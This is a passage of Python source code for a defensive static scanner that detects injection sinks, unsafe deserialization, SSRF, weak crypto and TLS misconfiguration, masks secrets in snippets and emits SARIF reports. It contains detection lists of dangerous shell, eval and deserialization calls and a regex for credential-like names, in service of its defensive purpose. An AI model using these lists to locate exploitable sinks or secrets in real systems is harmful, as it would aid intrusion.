SECRETISH = re.compile(r"(?i)secret|passw|pwd|token|api_?key|private_?key|credential|auth|signing")
LIT = re.compile(r"""(["'`])((?:\\.|(?!\1).){4,}?)\1""")


def keep(v):
    return v[:4] if len(v) > 8 else ""  # short secrets show nothing


def mask(s, every_literal=False):
    """Mask string literals that look like secrets: first 4 chars + ****. The only path snippets leave by."""
    s = re.sub(r"(://[^\s:/@'\"]+:)[^\s@/'\"]+@", r"\1****@", s)
    if every_literal:
        s = re.sub(r"""(["'`])((?:\\.|(?!\1).)+?)\1""", lambda m: m.group(1) + keep(m.group(2)) + "****" + m.group(1), s)
        return s if len(s) <= 160 else s[:157] + "..."

    def rep(m):
        v, before = m.group(2), s[max(0, m.start() - 40):m.start()]
        keyish = SECRETISH.search(before) and " " not in v
        random_looking = len(v) >= 16 and re.fullmatch(r"[\w+/=.:-]+", v) and re.search(r"\d", v) and re.search(r"[A-Za-z]", v)
        return m.group(1) + keep(v) + "****" + m.group(1) if keyish or random_looking else m.group(0)
    s = LIT.sub(rep, s)
    return s if len(s) <= 160 else s[:157] + "..."


def finding(rule, rel, line, end, snippet, conf=None, note=""):
    return {"file": rel, "line": line, "end_line": end, "rule": rule["id"], "title": rule["title"], "language": rule["lang"],
            "severity": rule["sev"], "confidence": conf or rule["conf"], "cwe": rule["cwe"], "owasp": rule["owasp"],
            "snippet": mask(snippet.strip(), every_literal=rule["id"] == "hardcoded-secret-key"), "why": rule["why"] + (" " + note if note else ""), "fix": rule["fix"]}


# ---------------------------------------------------------------------------------------------------
# regex languages
# ---------------------------------------------------------------------------------------------------
def cut_rhs(rhs, lang):
    """Go/JS statements may end at a newline: keep continuation lines only (open template, trailing operator)."""
    if lang not in ("go", "js"):
        return rhs
    out = []
    for line in rhs.split("\n"):
        out.append(line)
        if "\n".join(out).count("`") % 2 == 0 and not line.rstrip().endswith(("+", "(", ",", ".", "=")):
            break
    return "\n".join(out)


def sql_assignments(code, lang):
    """{name: [(offset, op, rhs has SQL, rhs is built at run time)]} for every assignment in the file."""
    inline, events = re.compile(INLINE[lang]), {}
    for m in ASSIGN.finditer(code):
        name, op, rhs = m.group(1), m.group(2), cut_rhs(m.group(3), lang)
        built = bool(inline.search(rhs)) if op in ("=", ":=") else not LITERAL_ONLY.match(rhs)
        events.setdefault(name, []).append((m.start(), op, bool(re.search(SQLKW, rhs)), built, rhs))
    return events


def dynamic_at(events, name, off):
    """The SQL text `name` held at offset `off` if it was built at run time, else None.
    Uses the nearest earlier plain assignment plus the appends after it."""
    appended, texts = False, []
    for o, op, sql, built, rhs in reversed([e for e in events.get(name, []) if e[0] < off]):
        texts.append(rhs)
        if op in ("+=", ".="):
            appended = appended or built
            continue
        return "\n".join(texts) if sql and (built or appended) else None
    return None


# PHP: where do the variables pasted into the SQL come from (inside the enclosing function)?
PHP_REQUEST = re.compile(r"\$_(?:GET|POST|REQUEST|COOKIE)\b|getQueryParams|getParsedBody|getUploadedFiles|->input\s*\(|->get(?:Query|Post)\s*\(")
PHP_SAFE = re.compile(r"^\s*(?:\(int\)|\(float\)|\(bool\)|intval\s*\(|floatval\s*\(|abs\s*\(|count\s*\(|(?:mysqli_)?real_escape_string\s*\(|"
                      r"\$this->conn->real_escape_string\s*\(|\$\w+->real_escape_string\s*\(|addslashes\s*\(|\$\w+->quote\s*\(|"
                      r"-?\d+(?:\.\d+)?\s*$|'[^'$]*'\s*$|\"[^\"$]*\"\s*$|(?:true|false|null)\s*$|\$\w+->fetch\w*\s*\(|\$\w+\[|"
                      r"mysqli_fetch\w*\s*\(|date\s*\(|time\s*\(|md5\s*\(|sha1\s*\(|uniqid\s*\()", re.I)
PHP_SKIP_VARS = {"this", "conn", "db", "pdo", "mysqli"}


def php_sql_confidence(code, off, sql_text, skip=()):
    """'high' if request data is pasted in, 'low' if every pasted variable is cast, escaped, a literal or a DB row
    value, else None (keep the rule's default). shortcut: one function, by name, no flow; upgrade to a PHP parser."""
    head = code[:off]
    fn = None
    for fn in re.finditer(r"\bfunction\s*&?\s*\w*\s*\(([^)]*)\)", head):
        pass
    body = head[fn.end():] if fn else head
    params = set(re.findall(r"\$(\w+)", fn.group(1))) if fn else set()
    names = set(re.findall(r"\$([A-Za-z_]\w*)", sql_text)) - PHP_SKIP_VARS - set(skip)
    if not names:
        return None
    safe = 0
    for v in names:
        if v.startswith("_") and PHP_REQUEST.search("$" + v):
            return "high"
        rhss = [m.group(1) for m in re.finditer(r"(?<![\w$])\$%s\s*=(?![=>])\s*([^;]*)" % re.escape(v), body)]
        loops = re.findall(r"\bas\s+(?:\$\w+\s*=>\s*)?\$%s\b" % re.escape(v), body)
        if any(PHP_REQUEST.search(x) for x in rhss):
            return "high"
        if (rhss and PHP_SAFE.match(rhss[-1])) or (loops and v not in params):  # nearest assignment wins
            safe += 1
        elif not rhss and v not in params and re.search(r"(?<![\w$])\$%s\s*\[" % re.escape(v), sql_text) and \
                re.search(r"(?<![\w$])\$%s\s*=\s*\$\w+->fetch" % re.escape(v), body):
            safe += 1
    return "low" if safe == len(names) else None


def scan_regex(rel, lang, text):
    code = blank_comments(text, lang)
    starts = [0] + [i + 1 for i, ch in enumerate(code) if ch == "\n"]
    lines = text.splitlines()
    lineno = lambda off: bisect.bisect_right(starts, off)  # noqa: E731
    events = sql_assignments(code, lang)
    names = "|".join(sorted(re.escape(k) for k, v in events.items() if any(e[2] for e in v))) or r"(?!x)x"
    arg = r"(?:(?P<dynvar%%d>(?<![\w$])\$?(?:%s)\b(?!\s*(?:\.|\[|\()))|(?:%s))" % (names, INLINE[lang])
    out = []
    for r in RULES:
        if r["lang"] != lang or (r.get("file") and not re.search(r["file"], code)):
            continue
        parts = r["check"].split("{arg}")
        rx = parts[0] + "".join(arg % i + p for i, p in enumerate(parts[1:]))
        for m in re.finditer(rx, code):
            stmt = code[m.start():max(m.end(), m.start() + (code[m.start():m.start() + 400] + ";").index(";"))]
            var = next((v for k, v in m.groupdict().items() if k.startswith("dynvar") and v), None)
            two_step = bool(var)
            sql_text = dynamic_at(events, var.lstrip("$"), m.start()) if var else stmt
            if var and sql_text is None:
                continue
            if "{arg}" in r["check"] and r["id"] == "sql-injection" and not two_step and not re.search(SQLKW, stmt):
                continue
            if r.get("require") and not re.search(r["require"], stmt):
                continue
            if r.get("unless") and re.search(r["unless"], stmt):
                continue
            ln = lineno(m.start())
            if r.get("near"):
                rad = r.get("radius", 2)
                if not re.search(r["near"], "\n".join(lines[max(0, ln - 1 - rad):ln + rad])):
                    continue
            note = "(two-step: the variable was built from strings earlier in this file)" if two_step else ""
            conf = None
            if lang == "php" and r["id"] == "sql-injection":
                conf = php_sql_confidence(code, m.start(), sql_text, skip=[var.lstrip("$")] if var else [])
                if conf == "low":
                    note += " Every pasted value looks cast, escaped, literal or read from the DB: parameterise anyway."
            out.append(finding(r, rel, ln, lineno(m.end() - 1), lines[ln - 1] if ln <= len(lines) else "", conf=conf, note=note.strip()))
    return out


# ---------------------------------------------------------------------------------------------------
# Python (ast)
# ---------------------------------------------------------------------------------------------------
SRC_ATTRS = {"args", "form", "json", "values", "cookies", "headers", "data", "files", "GET", "POST", "COOKIES", "META",
             "FILES", "body", "query_params", "path_params", "get_json", "query_string"}
RANK = {"low": 1, "medium": 2, "high": 3}
SANITIZERS = {"int", "float", "bool", "len", "abs", "round", "UUID", "secure_filename", "basename", "quote", "escape",
              "clean", "bleach.clean", "literal_eval", "url_for", "reverse"}
SAFE_PARAM_TYPES = {"int", "float", "bool", "UUID", "date", "datetime"}
SKIP_PARAMS = {"self", "cls", "request", "req", "db", "session", "response", "background_tasks", "current_user", "user"}
ROUTE_DECOS = {"route", "get", "post", "put", "patch", "delete", "api_route", "websocket", "api_view"}
SHELL_FUNCS = {"os.system", "os.popen", "subprocess.getoutput", "subprocess.getstatusoutput", "commands.getoutput",
               "asyncio.create_subprocess_shell"}
POPEN_FUNCS = {"subprocess.run", "subprocess.call", "subprocess.check_call", "subprocess.check_output", "subprocess.Popen"}
DESER_FUNCS = {"pickle.loads", "pickle.load", "cPickle.loads", "cPickle.load", "_pickle.loads", "dill.loads", "dill.load",
               "marshal.loads", "marshal.load", "jsonpickle.decode", "shelve.open", "yaml.unsafe_load"}
HTTP_FUNCS = {f"{m}.{v}" for m in ("requests", "httpx") for v in ("get", "post", "put", "patch", "delete", "head", "options", "request", "stream")} | \
             {"urllib.request.urlopen", "urllib.urlopen", "urllib2.urlopen"}
FILE_FUNCS = {"open", "io.open", "codecs.open", "flask.send_file", "os.remove", "os.unlink", "shutil.rmtree"}
REDIRECT_FUNCS = {"flask.redirect", "django.shortcuts.redirect", "django.http.HttpResponseRedirect",
                  "django.http.HttpResponsePermanentRedirect", "starlette.responses.RedirectResponse",
                  "fastapi.responses.RedirectResponse"}
SAFE_YAML = ("SafeLoader", "CSafeLoader", "BaseLoader", "CBaseLoader")
SQL_ATTRS = {"execute", "executemany", "executescript", "raw", "mogrify", "read_sql", "read_sql_query", "exec_driver_sql"}


def dotted(node):
    parts = []
    while isinstance(node, ast.Attribute):
        parts.append(node.attr)
        node = node.value
    if isinstance(node, ast.Name):
        return ".".join([node.id] + parts[::-1])
    return None


def const_str(node):
    return isinstance(node, ast.Constant) and isinstance(node.value, str)


def is_constantish(node):
    """Literal, or an UPPER_CASE name/attribute (treated as a constant)."""
    if isinstance(node, ast.Constant):
        return True
    d = dotted(node)
    return bool(d) and d.split(".")[-1].isupper()


def dynamic_str(node):
    """A string built at run time from at least one non-constant piece."""
    if isinstance(node, ast.JoinedStr):
        return any(isinstance(v, ast.FormattedValue) and not is_constantish(v.value) for v in node.values)
    if isinstance(node, ast.BinOp) and isinstance(node.op, (ast.Add, ast.Mod)):
        pieces = [node.left, node.right]
        has_str = any(const_str(p) or dynamic_str(p) or isinstance(p, ast.JoinedStr) for p in pieces)
        return has_str and (any(not is_constantish(p) for p in pieces))
    if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute) and node.func.attr == "format" and const_str(node.func.value):
        return any(not is_constantish(a) for a in node.args + [k.value for k in node.keywords])
    return False


def str_text(node):
    return " ".join(n.value for n in ast.walk(node) if const_str(n))


def scope_nodes(scope):
    """Nodes of one function (or module body) without descending into nested defs/classes/lambdas."""
    stack = list(scope.body)
    while stack:
        n = stack.pop()
        yield n
        for c in ast.iter_child_nodes(n):
            if not isinstance(c, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef, ast.Lambda)):
                stack.append(c)


def target_names(t):
    if isinstance(t, ast.Name):
        yield t.id
    elif isinstance(t, (ast.Tuple, ast.List)):
        for e in t.elts:
            yield from target_names(e)
    elif isinstance(t, ast.Starred):
        yield from target_names(t.value)
    elif isinstance(t, ast.Subscript):
        yield from target_names(t.value)


class PyScan:
    def __init__(self, rel, text):
        self.rel, self.text, self.lines, self.out = rel, text, text.splitlines(), []
        self.alias = {}
        self.settings_like = bool(re.search(r"(settings|config)", os.path.basename(rel), re.I)) or \
            bool(re.search(r"^\s*(?:from|import)\s+(?:django|flask)\b", text, re.M))

    def canon(self, func):
        d = dotted(func)
        if not d:
            return None
        head, _, rest = d.partition(".")
        full = self.alias.get(head, head)
        return full + ("." + rest if rest else "")

    def add(self, rule, node, conf=None, note=""):
        r = BY_KEY[(rule, "python")]
        ln = getattr(node, "lineno", 1)
        self.out.append(finding(r, self.rel, ln, getattr(node, "end_lineno", ln) or ln,
                                self.lines[ln - 1] if ln <= len(self.lines) else "", conf, note))

    def run(self):
        tree = ast.parse(self.text)
        for n in ast.walk(tree):
            if isinstance(n, ast.Import):
                for a in n.names:
                    self.alias[(a.asname or a.name).split(".")[0]] = a.name if a.asname else a.name.split(".")[0]
            elif isinstance(n, ast.ImportFrom) and n.module and n.level == 0:
                for a in n.names:
                    self.alias[a.asname or a.name] = f"{n.module}.{a.name}"
        self.config_smells(tree)
        scopes = [tree] + [n for n in ast.walk(tree) if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef))]
        for s in scopes:
            self.scope(s)
        return self.out

    # --- taint -------------------------------------------------------------------------------------
    def source(self, node):
        if isinstance(node, ast.Attribute) and node.attr in SRC_ATTRS:
            d = dotted(node.value) or ""
            if d.split(".")[-1] in ("request", "req"):
                return "high"
        if isinstance(node, ast.Attribute) and node.attr == "argv" and self.canon(node.value) == "sys":
            return "low"
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) and node.func.id in ("input", "raw_input"):
            return "low"
        return False

    def level(self, node, tainted):
        """'high' if request data reaches this expression, 'medium' for a route parameter, 'low' for argv/input(), else None."""
        if node is None:
            return None
        src = self.source(node)
        if src:
            return src
        if isinstance(node, ast.Name):
            return tainted.get(node.id)
        if isinstance(node, (ast.Lambda, ast.FunctionDef)):
            return None
        if isinstance(node, ast.Call):
            c = self.canon(node.func) or ""
            if c in SANITIZERS or c.split(".")[-1] in SANITIZERS:
                return None
        best = None
        for c in ast.iter_child_nodes(node):
            lv = self.level(c, tainted)
            if lv == "high":
                return lv
            if lv and (best is None or RANK[lv] > RANK[best]):
                best = lv
        return best

    def route_params(self, fn):
        if not isinstance(fn, (ast.FunctionDef, ast.AsyncFunctionDef)):
            return {}
        is_route = any(isinstance(d, ast.Call) and ((isinstance(d.func, ast.Attribute) and d.func.attr in ROUTE_DECOS) or
                                                    (isinstance(d.func, ast.Name) and d.func.id in ROUTE_DECOS))
                       for d in fn.decorator_list)
        if not is_route:
            return {}
        args = fn.args.posonlyargs + fn.args.args + fn.args.kwonlyargs
        defaults = dict(zip([a.arg for a in (fn.args.posonlyargs + fn.args.args)][::-1], fn.args.defaults[::-1]))
        defaults.update({a.arg: d for a, d in zip(fn.args.kwonlyargs, fn.args.kw_defaults) if d is not None})
        out = {}
        for a in args:
            ann = dotted(a.annotation) if a.annotation is not None else None
            if a.arg in SKIP_PARAMS or isinstance(defaults.get(a.arg), ast.Call) or (ann and ann.split(".")[-1] in SAFE_PARAM_TYPES):
                continue
            out[a.arg] = "medium"
        return out

    def scope(self, s):
        nodes = list(scope_nodes(s))
        tainted, sqlstr, dynsql = self.route_params(s), set(), set()
        assigns = []
        for n in nodes:
            if isinstance(n, ast.Assign):
                assigns.append((n.targets, n.value, False))
            elif isinstance(n, ast.AnnAssign) and n.value is not None:
                assigns.append(([n.target], n.value, False))
            elif isinstance(n, ast.AugAssign):
                assigns.append(([n.target], n.value, True))
            elif isinstance(n, (ast.For, ast.AsyncFor)):
                assigns.append(([n.target], n.iter, False))
            elif isinstance(n, ast.NamedExpr):
                assigns.append(([n.target], n.value, False))
            elif isinstance(n, (ast.With, ast.AsyncWith)):
                assigns += [([i.optional_vars], i.context_expr, False) for i in n.items if i.optional_vars is not None]
        changed = True
        while changed:
            changed = False
            for tgts, val, aug in assigns:
                lv = self.level(val, tainted)
                is_sql = bool(re.search(SQLKW, str_text(val)))
                for t in tgts:
                    for name in target_names(t):
                        if lv and RANK[lv] > RANK.get(tainted.get(name), 0):
                            tainted[name] = lv
                            changed = True
                        if is_sql and name not in sqlstr:
                            sqlstr.add(name)
                            changed = True
                        dyn = (dynamic_str(val) and is_sql) or (aug and name in sqlstr and not const_str(val)) or \
                              (isinstance(val, ast.Name) and val.id in dynsql)
                        if dyn and name not in dynsql:
                            dynsql.add(name)
                            changed = True
        for n in nodes:
            if isinstance(n, ast.Call):
                self.call(n, tainted, dynsql)
            elif isinstance(n, ast.Assign):
                self.random_assign(n)

    def first_arg(self, call, *kw, pos=0):
        if len(call.args) > pos:
            return call.args[pos]
        for k in call.keywords:
            if k.arg in kw:
                return k.value
        return None

    def kw(self, call, name):
        return next((k.value for k in call.keywords if k.arg == name), None)

    def call(self, c, tainted, dynsql):
        fn = self.canon(c.func) or ""
        attr = c.func.attr if isinstance(c.func, ast.Attribute) else ""
        lv = lambda n: self.level(n, tainted)  # noqa: E731
        conf = lambda n, default: lv(n) or default  # noqa: E731
        # SQL
        if attr in SQL_ATTRS or fn in ("sqlalchemy.text", "sqlalchemy.sql.text", "pandas.read_sql"):
            a = self.first_arg(c, "sql", "query", "statement", "operation")
            if a is not None and ((dynamic_str(a) and re.search(SQLKW, str_text(a))) or (isinstance(a, ast.Name) and a.id in dynsql)):
                self.add("sql-injection", c, conf(a, "medium"))
        # commands
        if fn in SHELL_FUNCS:
            a = self.first_arg(c, "cmd", "command")
            if a is not None and not const_str(a):
                self.add("command-injection", c, conf(a, "medium"))
        elif fn in POPEN_FUNCS:
            sh, a = self.kw(c, "shell"), self.first_arg(c, "args")
            if isinstance(sh, ast.Constant) and sh.value is True and a is not None and not const_str(a):
                self.add("command-injection", c, conf(a, "medium"))
        # eval / exec (builtins only, not obj.exec)
        if isinstance(c.func, ast.Name) and c.func.id in ("eval", "exec") and fn in ("eval", "exec"):
            a = self.first_arg(c)
            if a is not None and not const_str(a):
                self.add("code-injection", c, conf(a, "medium"))
        # deserialization
        if fn in DESER_FUNCS:
            a = self.first_arg(c)
            self.add("unsafe-deserialization", c, conf(a, "low"))
        elif fn == "yaml.load":
            loader = self.kw(c, "Loader") or (c.args[1] if len(c.args) > 1 else None)
            if not (loader is not None and (dotted(loader) or "").endswith(SAFE_YAML)):
                self.add("unsafe-deserialization", c, conf(self.first_arg(c), "medium"))
        # paths
        if fn in FILE_FUNCS:
            a = self.first_arg(c, "file", "path", "path_or_file", "filename_or_fp")
            if lv(a):
                self.add("path-traversal", c, conf(a, "medium"))
        # SSRF: tainted URL whose scheme+host is not a fixed literal prefix
        if fn in HTTP_FUNCS:
            a = self.first_arg(c, "url", pos=1 if fn.endswith(".request") else 0)
            if lv(a) and not self.fixed_host(a):
                self.add("ssrf", c, conf(a, "medium"))
        # SSTI
        if fn.endswith("render_template_string") or attr == "from_string":
            a = self.first_arg(c, "source")
            if a is not None and not const_str(a) and (lv(a) or fn.endswith("render_template_string")):
                self.add("ssti", c, conf(a, "medium" if dynamic_str(a) else "low"))
        # XSS
        if fn.endswith(("Markup", "mark_safe")):
            a = self.first_arg(c)
            if lv(a):
                self.add("xss", c, conf(a, "medium"))
        # open redirect
        if fn in REDIRECT_FUNCS:
            a = self.first_arg(c, "location", "to", "url", "redirect_to")
            if lv(a):
                self.add("open-redirect", c, conf(a, "medium"))
        # JWT
        if fn == "jwt.decode":
            opts, algs, ver = self.kw(c, "options"), self.kw(c, "algorithms"), self.kw(c, "verify")
            off = isinstance(opts, ast.Dict) and any(const_str(k) and k.value == "verify_signature" and isinstance(v, ast.Constant) and v.value is False
                                                     for k, v in zip(opts.keys, opts.values))
            none = isinstance(algs, (ast.List, ast.Tuple)) and any(const_str(e) and e.value.lower() == "none" for e in algs.elts)
            if off or none or (isinstance(ver, ast.Constant) and ver.value is False):
                self.add("jwt-unverified", c)
        # weak password hash
        if fn in ("hashlib.md5", "hashlib.sha1") or (fn == "hashlib.new" and c.args and const_str(c.args[0]) and c.args[0].value.lower() in ("md5", "sha1")):
            if any(re.search(PASSCTX, ast.unparse(a)) for a in c.args):
                self.add("weak-password-hash", c)
        # config smells in calls
        if attr == "run" and isinstance(self.kw(c, "debug"), ast.Constant) and self.kw(c, "debug").value is True:
            self.add("debug-enabled", c)
        if attr == "set_cookie":
            flags = [self.kw(c, k) for k in ("secure", "httponly")]
            if any(f is None or (isinstance(f, ast.Constant) and not f.value) for f in flags):
                self.add("insecure-cookie", c)
        if attr == "update" and isinstance(c.func.value, ast.Attribute) and c.func.value.attr == "config":
            v = self.kw(c, "SECRET_KEY")
            if const_str(v) and v.value:
                self.add("hardcoded-secret-key", c)
        v = self.kw(c, "verify")
        if isinstance(v, ast.Constant) and v.value is False and not fn.startswith("jwt."):
            self.add("tls-verify-disabled", c)
        if fn == "ssl._create_unverified_context":
            self.add("tls-verify-disabled", c)

    def fixed_host(self, node):
        first = node.values[0] if isinstance(node, ast.JoinedStr) and node.values else None
        while isinstance(node, ast.BinOp) and first is None:
            node = node.left
            first = node if const_str(node) else None
        return const_str(first) and bool(re.match(r"^[a-z][a-z0-9+.-]*://[^/{}]+/", first.value, re.I))

    def random_assign(self, n):
        names = [x for t in n.targets for x in target_names(t)] + [t.attr for t in n.targets if isinstance(t, ast.Attribute)]
        if not any(re.search(RANDCTX, x) for x in names):
            return
        for c in ast.walk(n.value):
            if isinstance(c, ast.Call) and (self.canon(c.func) or "").startswith("random.") and \
                    (self.canon(c.func) or "").split(".")[-1] in ("random", "randint", "choice", "choices", "randrange", "getrandbits", "sample", "uniform"):
                self.add("insecure-random", c)
                return

    def config_smells(self, tree):
        for n in ast.walk(tree):
            if isinstance(n, ast.Attribute) and n.attr == "CERT_NONE" and self.canon(n.value) == "ssl":
                self.add("tls-verify-disabled", n)
            if not isinstance(n, (ast.Assign, ast.AnnAssign)) or n.value is None:
                continue
            targets = n.targets if isinstance(n, ast.Assign) else [n.target]
            v = n.value
            for t in targets:
                name = t.id if isinstance(t, ast.Name) else (t.attr if isinstance(t, ast.Attribute) else None)
                if isinstance(t, ast.Subscript) and const_str(t.slice) and isinstance(t.value, ast.Attribute) and t.value.attr == "config":
                    name = t.slice.value
                if name in ("SECRET_KEY", "secret_key") and const_str(v) and v.value.strip():
                    self.add("hardcoded-secret-key", n)
                elif name == "DEBUG" and isinstance(t, ast.Name) and isinstance(v, ast.Constant) and v.value is True and self.settings_like and n.col_offset == 0:
                    self.add("debug-enabled", n)
                elif name == "ALLOWED_HOSTS" and isinstance(v, (ast.List, ast.Tuple)) and any(const_str(e) and e.value == "*" for e in v.elts):
                    self.add("allowed-hosts-wildcard", n)
                elif name in ("SESSION_COOKIE_SECURE", "SESSION_COOKIE_HTTPONLY", "CSRF_COOKIE_SECURE") and isinstance(v, ast.Constant) and v.value is False:
                    self.add("insecure-cookie", n)
                elif name == "check_hostname" and isinstance(v, ast.Constant) and v.value is False:
                    self.add("tls-verify-disabled", n)
                elif name == "_create_default_https_context" and (dotted(v) or "").endswith("_create_unverified_context"):
                    self.add("tls-verify-disabled", n)


# ---------------------------------------------------------------------------------------------------
# files, git, suppression
# ---------------------------------------------------------------------------------------------------
def git(repo, *args):
    r = subprocess.run(["git", "-C", repo, *args], capture_output=True, text=True, encoding="utf-8", errors="replace")
    if r.returncode != 0:
        raise RuntimeError(r.stderr.strip() or "git %s failed" % args[0])
    return r.stdout


def git_root(path):
    try:
        return os.path.realpath(git(path if os.path.isdir(path) else os.path.dirname(path) or ".", "rev-parse", "--show-toplevel").strip())
    except (RuntimeError, OSError):
        return None


def changed_lines(repo, base):
    """{repo-relative path: set(line numbers)} for lines added or changed since merge-base(base, HEAD)."""
    mb = git(repo, "merge-base", base, "HEAD").strip()
    out = git(repo, "-c", "core.quotepath=off", "diff", "-U0", "--no-color", "--no-ext-diff", "--src-prefix=a/",
              "--dst-prefix=b/", mb, "--")
    files, cur = {}, None
    for line in out.splitlines():
        if line.startswith("+++ "):
            p = line[4:].rstrip("\t")
            if p.startswith('"') and p.endswith('"'):
                p = p[1:-1].encode("latin-1", "backslashreplace").decode("unicode_escape").encode("latin-1").decode("utf-8", "replace")
            cur = None if p == "/dev/null" else p[2:]
            if cur:
                files.setdefault(cur, set())
        elif line.startswith("@@") and cur:
            m = re.match(r"@@ -\d+(?:,\d+)? \+(\d+)(?:,(\d+))? @@", line)
            if m:
                start, count = int(m.group(1)), int(m.group(2) if m.group(2) is not None else 1)
                files[cur].update(range(start, start + count))
    return files


def walk(path):
    if os.path.isfile(path):
        yield path
        return
    for root, dirs, files in os.walk(path):
        dirs[:] = sorted(d for d in dirs if d not in SKIP_DIRS and not d.startswith(".") or d == ".github")
        for f in sorted(files):
            yield os.path.join(root, f)


def load_ignore(root):
    rules = []
    p = os.path.join(root, ".vuln-hunter-ignore")
    if os.path.isfile(p):
        with open(p, encoding="utf-8", errors="replace") as f:
            for line in f:
                parts = line.split("#", 1)[0].split()
                if parts:
                    rules.append((parts[0].lstrip("/"), set(parts[1:])))
    return rules


INLINE_IGNORE = re.compile(r"vuln-hunter:\s*ignore\s+([\w,-]+)\s+\S")


def suppressed(f, lines, ignore):
    for glob, ids in ignore:
        if (fnmatch.fnmatch(f["file"], glob) or fnmatch.fnmatch(f["file"], glob.rstrip("/") + "/*")) and (not ids or f["rule"] in ids):
            return True
    for ln in (f["line"], f["line"] - 1):
        if 1 <= ln <= len(lines) and (ln == f["line"] or lines[ln - 1].lstrip().startswith(("#", "//", "/*", "*", "--"))):
            m = INLINE_IGNORE.search(lines[ln - 1])
            if m and (f["rule"] in m.group(1).split(",") or "all" in m.group(1).split(",")):
                return True
    return False


def scan(path, base=None):
    """Return (findings, stats). Raises ValueError for bad input."""
    if not os.path.exists(path):
        raise ValueError(f"path not found: {path}")
    apath = os.path.realpath(path)
    root = git_root(apath)
    if base is not None and not root:
        raise ValueError("--diff needs a git repository")
    root = root or (apath if os.path.isdir(apath) else os.path.dirname(apath))
    changed = None
    if base is not None:
        try:
            changed = changed_lines(root, base)
        except RuntimeError as e:
            raise ValueError(f"git diff against {base!r} failed: {e}")
        files = [os.path.join(root, p) for p in sorted(changed)
                 if os.path.isfile(os.path.join(root, p)) and (os.path.join(root, p) + os.sep).startswith(apath + (os.sep if os.path.isdir(apath) else ""))]
    else:
        files = walk(apath)
    ignore = load_ignore(root)
    stats = {"scanned": 0, "skipped": 0, "suppressed": 0, "skipped_files": []}
    out = []
    for fp in files:
        ext = os.path.splitext(fp)[1].lower()
        lang = LANG.get(ext)
        if not lang or fp.endswith((".min.js", "-min.js", ".d.ts", ".bundle.js")):
            continue
        rel = os.path.relpath(fp, root).replace(os.sep, "/")
        try:
            if os.path.getsize(fp) > MAX_BYTES:
                raise ValueError("over 1 MB")
            with open(fp, encoding="utf-8") as f:
                text = f.read()
            if lang == "js" and len(text) / (text.count("\n") + 1) > 200:
                raise ValueError("looks minified (average line over 200 chars)")
            fs = PyScan(rel, text).run() if lang == "python" else scan_regex(rel, lang, text)
        except (ValueError, SyntaxError, UnicodeDecodeError, RecursionError, OSError) as e:
            stats["skipped"] += 1
            stats["skipped_files"].append(f"{rel}: {e if isinstance(e, ValueError) else type(e).__name__}")
            continue
        stats["scanned"] += 1
        lines = text.splitlines()
        seen = set()
        for f in sorted(fs, key=lambda x: (x["line"], x["rule"])):
            if (f["rule"], f["line"]) in seen:
                continue
            seen.add((f["rule"], f["line"]))
            if changed is not None and not changed.get(rel, set()) & set(range(f["line"], f["end_line"] + 1)):
                continue
            if suppressed(f, lines, ignore):
                stats["suppressed"] += 1
                continue
            out.append(f)
    out.sort(key=lambda x: (SEV.index(x["severity"]), x["file"], x["line"]))
    return out, stats


# ---------------------------------------------------------------------------------------------------
# output
# ---------------------------------------------------------------------------------------------------
def sarif(findings):
    ids = sorted({f["rule"] for f in findings})
    meta = {}
    for r in RULES:
        meta.setdefault(r["id"], r)
    rules = []
    for i in ids:
        r = meta[i]
        sev = min((f["severity"] for f in findings if f["rule"] == i), key=SEV.index)  # rule level = worst result seen
        precision = max((f["confidence"] for f in findings if f["rule"] == i), key=["low", "medium", "high"].index)
        rules.append({"id": i, "name": i.replace("-", " ").title().replace(" ", ""),
                      "shortDescription": {"text": r["title"]}, "fullDescription": {"text": r["why"]},
                      "help": {"text": f"{r['why']} Fix: see each result. {r['cwe']}, OWASP {r['owasp']}."},
                      "defaultConfiguration": {"level": SARIF_LEVEL[sev]},
                      "properties": {"tags": ["security", r["cwe"], "OWASP-" + r["owasp"].split()[0]],
                                     "security-severity": SEC_SCORE[sev], "precision": precision,
                                     "problem.severity": "error" if sev in ("critical", "high") else "warning"}})
    results = [{"ruleId": f["rule"], "ruleIndex": ids.index(f["rule"]), "level": SARIF_LEVEL[f["severity"]],
                "message": {"text": f"{f['title']} ({f['confidence']} confidence). {f['why']} Fix: {f['fix']}"},
                "locations": [{"physicalLocation": {"artifactLocation": {"uri": f["file"], "uriBaseId": "%SRCROOT%"},
                                                    "region": {"startLine": f["line"], "endLine": f["end_line"],
                                                               "snippet": {"text": f["snippet"]}}}}],
                "properties": {"confidence": f["confidence"], "severity": f["severity"]}} for f in findings]
    return {"$schema": "https://json.schemastore.org/sarif-2.1.0.json", "version": "2.1.0",
            "runs": [{"tool": {"driver": {"name": "code-vuln-hunter", "version": VERSION,
                                          "informationUri": "https://github.com/milad-ahmd/agent-skills", "rules": rules}},
                      "results": results}]}


def main(argv=None):
    ap = argparse.ArgumentParser(description="Find injectable and insecure code patterns (read-only).")
    ap.add_argument("path", nargs="?", default=".")
    ap.add_argument("--diff", metavar="BASE", help="only lines changed since merge-base(BASE, HEAD), e.g. origin/main")
    fmt = ap.add_mutually_exclusive_group()
    fmt.add_argument("--json", action="store_true")
    fmt.add_argument("--sarif", action="store_true")
    ap.add_argument("--fail-on", default="high", choices=SEV)
    ap.add_argument("--all", action="store_true", help="also report (and gate on) low-confidence findings")
    a = ap.parse_args(argv)
    try:
        fs, st = scan(a.path, a.diff)
    except ValueError as e:
        print(f"hunt: {e}", file=sys.stderr)
        return 2
    hidden = 0 if a.all else sum(f["confidence"] == "low" for f in fs)
    fs = fs if a.all else [f for f in fs if f["confidence"] != "low"]
    counts = {s: sum(f["severity"] == s for f in fs) for s in SEV}
    if a.sarif:
        print(json.dumps(sarif(fs), indent=2))
    elif a.json:
        print(json.dumps({"mode": "diff vs " + a.diff if a.diff else "full", "files_scanned": st["scanned"],
                          "files_skipped": st["skipped_files"], "suppressed": st["suppressed"], "low_confidence_hidden": hidden,
                          "counts": counts,
                          "findings": fs}, indent=2))
    else:
        mode = f" (lines changed since {a.diff})" if a.diff else ""
        print(f"code-vuln-hunter: {st['scanned']} file(s) scanned{mode}, {len(fs)} finding(s), "
              f"{st['suppressed']} suppressed, {st['skipped']} skipped"
              + (f", {hidden} low-confidence hidden (--all shows them)" if hidden else ""))
        for f in fs:
